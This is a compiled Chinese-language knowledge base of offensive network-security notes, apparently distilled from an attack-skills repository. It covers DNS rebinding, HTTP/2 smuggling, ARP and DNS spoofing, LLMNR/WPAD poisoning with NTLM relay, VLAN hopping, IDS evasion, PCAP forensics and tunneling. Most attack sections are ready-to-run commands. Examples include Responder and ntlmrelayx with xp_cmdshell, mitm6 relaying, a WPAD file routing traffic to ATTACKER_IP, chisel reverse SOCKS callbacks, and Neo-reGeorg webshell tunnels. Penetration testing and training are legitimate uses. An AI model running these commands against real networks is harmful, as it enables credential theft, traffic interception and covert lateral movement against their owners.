# 协议逆向与流量分析

协议逆向与流量分析方法论文档。

<!-- from dns-rebinding.md -->
# DNS Rebinding

> 来源提炼: yaklang/hack-skills (dns-rebinding-attacks)
> 通过 DNS 操纵绕过同源策略的客户端侧攻击

## 核心原理

浏览器同源策略绑定 `protocol + host + port`，host 在连接时经 DNS 解析。攻击者控制 `attacker.com` 的 DNS:

1. 第一次解析 → 攻击者 IP(投放恶意 JS)
2. 第二次解析 → 内网 IP
3. 浏览器认为同源(`attacker.com`)
4. JS 读取内网服务响应

关键: SOP 检查的是主机名字符串，不是解析后的 IP。

## TTL 与浏览器 DNS 缓存

| 浏览器 | 内部缓存 | 绕过 |
|--------|---------|------|
| Chrome | 约 60s 最小值 | 等 60s / 多子域 |
| Firefox | 约 60s | 可调 network.dnsCacheExpiration |
| Safari | 较短 | 同左 |
| Edge | 同 Chrome | 同 Chrome |

绕过策略: 多 A 记录(同时返回攻击者+目标 IP，攻击者 IP 被防火墙阻断后回退内网 IP)、子域泛洪(每个子域新解析)、service worker 延迟。

## 攻击变体

- 经典 HTTP rebinding: 等缓存过期后 fetch 内网服务，`navigator.sendBeacon` 外传。
- WebSocket rebinding: WS 连接跨 rebinding 持久。
- TOCTOU: 服务端校验 DNS 时通过，连接复用/重定向时 rebinding 到内网 IP(与 SSRF 混合)。
- 多 A 记录(最快): 攻击者 IP 首次加载 JS 后阻断，回退内网 IP。

## 高价值目标

| 目标 | 端口 | 原因 |
|------|------|------|
| 云元数据 | 169.254.169.254:80 | 实例凭据/token |
| Docker API | 172.17.0.1:2375 | 容器创建/挂载→RCE |
| K8s API | 10.96.0.1:443/6443 | Pod 创建/secret |
| 内网面板 | 各端口 | 路由/NAS/打印机/SCADA |
| Elasticsearch | :9200 | 数据外传 |
| Redis | :6379 | 数据读/配置 RCE |
| Consul/etcd | :8500/2379 | 服务发现/密钥 |

云元数据 IMDSv2 防御要求 `X-aws-ec2-metadata-token` 头，rebinding 在 no-cors 下难设置自定义头。

## 工具

| 工具 | 用途 |
|------|------|
| Singularity | 完整 DNS rebinding 框架 (nccgroup) |
| rbndr.us | 零配置 rebind DNS 服务 |
| whonow | 动态 DNS rebinding 服务器 |
| dnsrebinder | 最小 Python DNS 服务器 |

rbndr.us 格式: `<hex-ip1>.<hex-ip2>.rbndr.us`，如 `7f000001.c0a80101.rbndr.us`。

## DNS Rebinding vs SSRF

| 维度 | DNS Rebinding | SSRF |
|------|--------------|------|
| 执行上下文 | 客户端(浏览器) | 服务端 |
| 绕过 | 同源策略 | 网络访问控制 |
| 攻击者控制 | DNS 解析 | 服务端发送的 URL/请求 |
| 凭据 | 浏览器自动带 cookie | 无用户凭据 |
| 协议 | HTTP/WS(浏览器限制) | 任意(gopher/file 等) |

## 防御与绕过

- DNS pinning → 多 A 记录/子域/等缓存过期/CNAME 链。
- Host 头校验 → 内网服务常不检查 Host、IP vhost 不检查、通配符 vhost。
- Private Network Access(PNA) → 仅 Chrome 部分执行、WS 不触发 preflight、HTTPS→HTTP 降级。
- 内网服务鉴权、网络分段为根本缓解。

<!-- from http2-attacks.md -->
# HTTP/2 协议层攻击面

> 来源提炼: yaklang/hack-skills (http2-specific-attacks)
> 覆盖 h2c 走私、伪头注入、HPACK 攻击、多路复用竞态、H2→H1 降级缺陷

## 攻击面总览

| 特性 | 攻击面 |
|------|--------|
| 二进制分帧 | 帧级操纵、解析器差异 |
| HPACK 压缩 | 压缩 oracle(CRIME/BREACH)、表投毒 |
| 多路复用 | 单包竞态、RST_STREAM 泛洪 |
| Server push | 未经请求的推送缓存投毒 |
| 伪头(`:method`/`:path`/`:authority`/`:scheme`) | 注入、请求分裂、路径差异 |

## h2c 明文走私

h2c 是经 HTTP/1.1 `Upgrade` 协商的无 TLS HTTP/2。反向代理若盲目转发 `Upgrade: h2c` 头，可绕过代理层访问控制(路径 ACL、WAF、限流、鉴权、IP 限制)。

```bash
curl -v --http1.1 https://target.com/ \
  -H "Upgrade: h2c" \
  -H "HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA" \
  -H "Connection: Upgrade, HTTP2-Settings"
# 101 Switching Protocols → h2c 支持
```

```bash
# h2csmuggler
python3 h2csmuggler.py -x https://target.com/ --test
python3 h2csmuggler.py -x https://target.com/ -X GET -p /admin/users
```

## 伪头注入

- 路径差异: `:path: /public/../admin/users` → 代理匹配 `/public/*`，后端归一化到 `/admin`。
- 重复伪头: 代理用第一个 `:path` 路由，后端用最后一个。
- authority vs Host 不一致: `:authority: public.target.com` + `host: admin.internal.target.com`。
- scheme 操纵: `:scheme: http` 可能被后端当"内部"请求。

## HPACK 压缩攻击

- CRIME/BREACH: 攻击者控制部分头 + 同上下文秘密 → 匹配猜测→更小帧→oracle(比原 CRIME 难，HPACK 用静态+动态表)。
- 动态表投毒: 连接复用场景下跨请求泄漏。

## 多路复用滥用

- 单包攻击(竞态): 多个请求打包进同一 TCP 段，服务端真正同时处理。用 `h2` 库一次 `sendall` 发全部帧。
- RST_STREAM 泛洪(CVE-2023-44487 "Rapid Reset"): HEADERS→RST_STREAM 循环，客户端不等待响应，放大服务端 CPU。
- PRIORITY 操纵: exclusive+weight=256 饿死其他请求。

## H2→H1 降级缺陷

- 二进制头注入: H2 头值内 `\r\n` 是合法数据，降级 H1 时变成真实换行→头注入。
- Transfer-Encoding 走私: H2 规范禁止 `transfer-encoding`，代理降级时透传→后端 chunked→H2.TE。
- Content-Length 不一致: H2 用帧长，代理降级生成 CL 与攻击者 CL 冲突→走私。
- 头名大小写: H2 要求小写，`Transfer-Encoding` 大写非法但可能透传为合法 H1 头。

## 工具

| 工具 | 用途 |
|------|------|
| h2csmuggler | h2c 升级走私 |
| http2smugl | H2 特定 desync |
| h2 (Python) | H2 协议库造帧 |
| nghttp2 | H2 客户端/服务端 |
| Burp HTTP Request Smuggler | 自动化变体扫描 |
| curl --http2 | 快速探测 |

<!-- from index.md -->
# skill-protocol references index

知识按需读，模型自主判断，不作为硬性规则。共 6 个文件。

**职责边界**：仅网络协议层——PCAP / 协议逆向 / 隧道 / HTTP2 / DNS。应用层 Web 漏洞归 `skill-web`，移动端流量拦截归 `skill-android`。

- dns-rebinding.md
- http2-attacks.md
- network-protocol-attacks.md
- protocol-reverse-methodology.md
- traffic-analysis-pcap.md
- tunneling-and-pivoting.md

<!-- from network-protocol-attacks.md -->
# 二层/三层网络协议攻击

> 来源提炼: yaklang/hack-skills (network-protocol-attacks)
> 覆盖 ARP 欺骗、名称解析投毒(LLMNR/NBT-NS/mDNS)、WPAD 滥用、DHCPv6、VLAN 跳跃、STP 操纵、DNS 欺骗、IPv6 攻击、IDS/IPS 规避

## ARP 欺骗 (MitM 定位)

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP &
arpspoof -i eth0 -t GATEWAY_IP VICTIM_IP &
# bettercap
bettercap -iface eth0
> set arp.spoof.targets VICTIM_IP
> arp.spoof on
> net.sniff on
```

检测指标: ARP 表重复 MAC、非网关 IP 的 gratuitous ARP 风暴；对策 `arpwatch`、静态 ARP、802.1X。

## 名称解析投毒 (LLMNR/NBT-NS/mDNS)

```bash
responder -I eth0 -dwPv   # 捕获凭据
responder -I eth0 -A      # 被动分析
```

哈希格式与破解:

| 协议 | 类型 | hashcat 模式 | 可破解性 |
|------|------|-------------|---------|
| NTLMv1 | NetNTLMv1 | 5500 | 快，彩虹表可行 |
| NTLMv2 | NetNTLMv2 | 5600 | 中等，字典+规则 |
| NTLMv1-ESS | NetNTLMv1 | 5500 | 同 NTLMv1 |

```bash
hashcat -m 5600 hashes.txt wordlist.txt -r rules/best64.rule
```

中继代替破解:

```bash
ntlmrelayx.py -tf targets.txt -smb2support
ntlmrelayx.py -t ldaps://DC01 --delegate-access   # RBCD
ntlmrelayx.py -t mssql://DB01 -q "exec xp_cmdshell 'whoami'"
```

## WPAD 滥用

```bash
responder -I eth0 -wPv
```

流程: 客户端查 DHCP→DNS→LLMNR/NBT-NS 找 wpad，Responder 返回伪造 wpad.dat，浏览器走攻击者代理强制 NTLM 认证。

```javascript
function FindProxyForURL(url, host) {
    return "PROXY ATTACKER_IP:3128; DIRECT";
}
```

## DHCPv6 攻击 (mitm6)

即使纯 IPv4 网络，Windows 客户端默认发 DHCPv6 solicit。

```bash
mitm6 -d domain.com
ntlmrelayx.py -6 -t ldaps://DC01 -wh fakewpad.domain.com -l loot --delegate-access
```

前置条件: SMB signing 关闭(中继 SMB)、DC 不强制 LDAP signing(中继 LDAP)、Domain Computers 配额>0(默认 10)。

## VLAN 跳跃

```bash
# DTP switch spoofing
yersinia dtp -attack 1 -interface eth0
# double tagging (802.1Q)
from scapy.all import *
pkt = Ether()/Dot1Q(vlan=1)/Dot1Q(vlan=100)/IP(dst="TARGET")/ICMP()
sendp(pkt, iface="eth0")
```

对策: `switchport nonegotiate`、native VLAN 设为未用、trunk 端口裁剪。

## STP 操纵

```bash
yersinia stp -attack 4 -interface eth0   # 声明 root bridge
yersinia stp -attack 1 -interface eth0   # 拓扑变更泛洪
```

对策: BPDU Guard、Root Guard、`spanning-tree portfast bpduguard enable`。

## DNS 欺骗

```bash
bettercap -iface eth0
> set dns.spoof.domains target.com, *.target.com
> set dns.spoof.address ATTACKER_IP
> dns.spoof on
```

## IPv6 攻击

```bash
atk6-fake_router6 eth0 ATTACKER_IPV6_PREFIX/64   # 伪造 RA
atk6-parasite6 eth0                              # 邻居欺骗
```

## IDS/IPS 规避

| 技术 | 方法 | 工具 |
|------|------|------|
| IP 分片 | 载荷分散 | `nmap -f`、`fragroute` |
| TTL 操纵 | 到 IDS 过期到目标到达 | `fragroute` |
| 编码规避 | URL/Unicode/hex | 自定义 |
| 会话拼接 | TCP 载荷分段 | `fragroute`、`nmap --data-length` |
| 时间控制 | 慢扫描 | `nmap -T0/-T1` |
| 诱饵扫描 | 混合诱饵 IP | `nmap -D RND:10` |
| Idle/Zombie | 空闲主机代理扫描 | `nmap -sI ZOMBIE_IP` |

<!-- from protocol-reverse-methodology.md -->
# 协议逆向方法论

> 从抓包到还原协议结构的系统化流程

## 一、信息收集

### 1.1 抓包
```bash
# tcpdump
tcpdump -i eth0 -w capture.pcap host target.com

# tshark (Wireshark CLI)
tshark -i any -f "host target.com" -w capture.pcap

# mitmproxy
mitmproxy -s script.py --mode transparent
```

### 1.2 初步分析
```bash
# 协议分布
tshark -r capture.pcap -q -z io,phs

# TCP 流统计
tshark -r capture.pcap -q -z conv,tcp

# 提取 TCP 流
tshark -r capture.pcap -q -z follow,tcp,ascii,0
```

## 二、字段识别

### 2.1 固定字段模式
| 特征 | 含义 |
|------|------|
| 前 2-4 字节大端递增 | 长度字段 |
| `\x00` 结尾 | Null-terminated 字符串 |
| 固定位置相同值 | Magic/Version/Header |
| 高频重复模式 | Padding/对齐 |

### 2.2 长度字段检测
```python
def detect_length_fields(data, min_len=2, max_len=4):
    candidates = []
    for offset in range(len(data) - max_len):
        for size in range(min_len, max_len + 1):
            val = int.from_bytes(data[offset:offset+size], 'big')
            if 0 < val < len(data) and offset + size + val <= len(data):
                candidates.append((offset, size, val))
    return candidates
```

### 2.3 字段边界识别
```python
def find_field_boundaries(data, separator=b'\x00'):
    fields = []
    start = 0
    while start < len(data):
        end = data.find(separator, start)
        if end == -1:
            fields.append(data[start:])
            break
        fields.append(data[start:end])
        start = end + len(separator)
    return fields
```

## 三、状态机推断

### 3.1 消息序列分析
```python
from collections import defaultdict

def infer_state_machine(messages):
    """从消息序列推断状态转移"""
    transitions = defaultdict(lambda: defaultdict(int))
    for i in range(len(messages) - 1):
        current = messages[i]["type"]
        next_msg = messages[i + 1]["type"]
        transitions[current][next_msg] += 1
    return dict(transitions)
```

### 3.2 状态图生成
```python
def generate_dot(transitions, output="state_machine.dot"):
    with open(output, "w") as f:
        f.write("digraph StateMachine {\n")
        f.write('  rankdir=LR;\n')
        f.write('  node [shape=circle];\n')
        for src, dsts in transitions.items():
            for dst, count in dsts.items():
                f.write(f'  "{src}" -> "{dst}" [label="{count}"];\n')
        f.write("}\n")
```

## 四、加密/编码检测

### 4.1 常见编码特征
| 特征 | 编码 |
|------|------|
| A-Za-z0-9+/= | Base64 |
| 0-9a-f | Hex |
| 高熵 (>7.5 bits/byte) | 加密 |
| 重复 8 字节块 | DES-ECB |
| 单字节 XOR | XOR |

### 4.2 熵分析
```python
import math
from collections import Counter

def entropy(data):
    if not data:
        return 0
    freq = Counter(data)
    length = len(data)
    return -sum((c/length) * math.log2(c/length) for c in freq.values())
```

## 五、工具链

| 工具 | 用途 |
|------|------|
| Wireshark/tshark | 抓包分析 |
| mitmproxy | HTTP/HTTPS 代理 |
| Scapy | Python 包构造/解析 |
| protoc | Protocol Buffers 逆向 |
| pcap_minimal.py | 自定义 pcap 解析 |
| protocol_state_machine.py | 状态机推断 |

<!-- from traffic-analysis-pcap.md -->
# 流量分析与 PCAP 取证

> 来源提炼: yaklang/hack-skills (traffic-analysis-pcap)
> 覆盖 PCAP 修复、Wireshark 过滤、协议分析、数据提取、隐蔽信道检测、tshark 命令行

## PCAP 修复与转换

```bash
pcapfix corrupted.pcap -o fixed.pcap          # 修复
editcap -F pcap capture.pcapng capture.pcap    # pcapng→pcap
mergecap -w merged.pcap f1.pcap f2.pcap        # 合并
# magic: d4c3b2a1=pcap(LE) a1b2c3d4=pcap(BE) 0a0d0d0a=pcapng
```

## Wireshark 常用过滤

```text
ip.addr == 10.0.0.1 ; ip.src == 10.0.0.1 ; ip.dst == 10.0.0.1
http ; dns ; tcp ; ftp ; smtp ; tls ; icmp ; arp
tcp.stream eq 5 ; tcp.port == 80
tcp.flags.syn == 1 && tcp.flags.ack == 0
http.request.method == "POST" ; http.response.code >= 400
http.request.uri contains "login"
dns.qry.name contains "evil.com" ; dns.qry.type == 16
tls.handshake.type == 1 ; tls.handshake.extensions.server_name
frame contains "password" ; frame contains "flag{"
```

## 协议分析要点

- HTTP: Follow TCP Stream、File→Export Objects→HTTP、`http.authbasic` 抓 base64 凭据。
- HTTPS 解密: `SSLKEYLOGFILE` 环境变量导出浏览器预主密钥；Wireshark TLS 偏好加载；或 RSA 私钥(仅 RSA 密钥交换)。
- DNS 隧道检测: 子域名>30 字符、TXT 记录高量、固定域名一致查询、Base32/64 子域、单主机高频。
- FTP: 明文 USER/PASS，数据通道独立端口，Follow 数据流重建文件。
- SMTP: Follow 流取 MAIL FROM/RCPT TO/DATA，MIME base64 解附件。
- USB HID: `usb.transfer_type == 0x01`，8 字节 capdata 解码击键(byte[0]=修饰键, byte[2]=键码)。
- WiFi: `airodump-ng` 抓 WPA handshake，`hcxpcapngtool` 转 hash，`hashcat -m 22000`。
- ICMP exfil: `icmp && data.len > 48`、`icmp.type == 8`。

## 数据提取

```bash
# 文件雕刻
binwalk -e exported_stream.bin
foremost -i exported_stream.bin -o carved/
# 凭据: ftp || telnet || http.authbasic || smtp || pop || imap
# NTLM: ntlmssp.auth.username → user::domain:challenge:NTProofStr:blob → hashcat -m 5600
```

隐蔽信道指标: DNS 长子域、ICMP 大载荷、HTTP 编码头、固定 beacon 间隔(C2)。统计: `tshark -q -z io,stat,1`、`-z conv,tcp`。

## tshark 命令行

```bash
tshark -r cap.pcap -Y "http.request" -T fields -e http.host -e http.request.uri
tshark -r cap.pcap -Y "dns.flags.response==0" -T fields -e dns.qry.name | sort -u
tshark -r cap.pcap -Y "http.request.method==POST" -T fields -e http.file_data
tshark -r cap.pcap -q -z io,phs          # 协议层级
tshark -r cap.pcap -q -z conv,tcp        # 会话
tshark -r cap.pcap -q -z endpoints,ip    # 端点
tshark -r cap.pcap -q -z follow,tcp,ascii,0
tshark -r cap.pcap --export-objects http,/tmp/exported/
```

## 决策树

```
PCAP 打不开 → xxd|head 查 magic → pcapfix / editcap
概览 → io,phs + conv,tcp + endpoints,ip
HTTP → Export Objects + POST/password 过滤 + Follow stream
HTTPS → SSLKEYLOGFILE / RSA key
DNS → 长子域/高 TXT → 隧道/exfil
FTP/Telnet/SMTP → 明文凭据 + 文件/邮件重建
USB → HID 击键解码
WiFi → WPA handshake 破解 / deauth 检测
ICMP → 大载荷 → exfil/隧道
异常 → beacon 间隔(C2) / 异常端口(隐蔽信道)
```

<!-- from tunneling-and-pivoting.md -->
# 隧道与横向代理 (Tunneling & Pivoting)

> 来源提炼: yaklang/hack-skills (tunneling-and-pivoting)
> 覆盖 SSH 转发、Chisel、Ligolo-ng、socat、DNS/ICMP/HTTP 隧道、ProxyChains、Windows 横向、多层链式

## SSH 隧道

```bash
# 本地转发: 访问 INTERNAL_HOST:3306 经 localhost:3306
ssh -L 3306:INTERNAL_HOST:3306 user@PIVOT -N
# 远程转发: 暴露本机 8000 到 pivot 网络
ssh -R 9000:127.0.0.1:8000 user@PIVOT -N
# 动态 SOCKS
ssh -D 1080 user@PIVOT -N
# 跳板
ssh -J jump1,jump2 user@TARGET
```

## Chisel (反向 SOCKS 最常用)

```bash
# 攻击端
chisel server --reverse --port 8080
# 受害端
chisel client ATTACKER_IP:8080 R:socks
# 端口转发
chisel client ATTACKER:8080 R:3306:INTERNAL_DB:3306
```

## Ligolo-ng (透明 TUN 路由)

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601
# agent: ligolo-agent -connect ATTACKER_IP:11601 -ignore-cert
# 控制台: session → ifconfig → start
sudo ip route add 10.10.10.0/24 dev ligolo
# 双层: 每个 agent 一组路由
```

## socat

```bash
socat TCP-LISTEN:8080,fork TCP:INTERNAL:80      # TCP 转发
socat UDP-LISTEN:53,fork UDP:INTERNAL_DNS:53    # UDP 中继
socat OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork TCP:INTERNAL:80
```

## ProxyChains

```ini
# /etc/proxychains4.conf
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

```bash
proxychains nmap -sT -Pn -p 22,80,445 10.10.10.0/24
```

## Windows 横向

```cmd
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=INTERNAL_IP
plink.exe -ssh -D 1080 -N user@ATTACKER
```

## DNS / ICMP / HTTP 隧道

```bash
# DNS: iodine
iodined -f -c -P password 10.0.0.1 t1.yourdomain.com
iodine -f -P password t1.yourdomain.com
# dnscat2 (ruby dnscat2.rb / ./dnscat --dns=server=ATTACKER,port=53)
# ICMP: icmpsh / ptunnel-ng (TCP-over-ICMP)
# HTTP: Neo-reGeorg 生成 webshell → SOCKS
python3 neoreg.py generate -k PASSWORD
python3 neoreg.py -k PASSWORD -u http://TARGET/tunnel.php
```

## 出站选择矩阵

| 出站能力 | 工具 | 备注 |
|---------|------|------|
| TCP 任意端口 | Chisel / Ligolo-ng / SSH | 最快 |
| 仅 TCP 80/443 | Chisel(HTTP/S) / Neo-reGeorg | 混入 web 流量 |
| 仅 DNS(53/udp) | iodine / dnscat2 | 慢但隐蔽 |
| 仅 ICMP | ptunnel-ng / icmpsh | 极受限环境 |
| 无出站 | bind shell + 端口转发 | 需入站 |
| 仅 webshell | Neo-reGeorg / Tunna | 仅 HTTP 上传可用 |

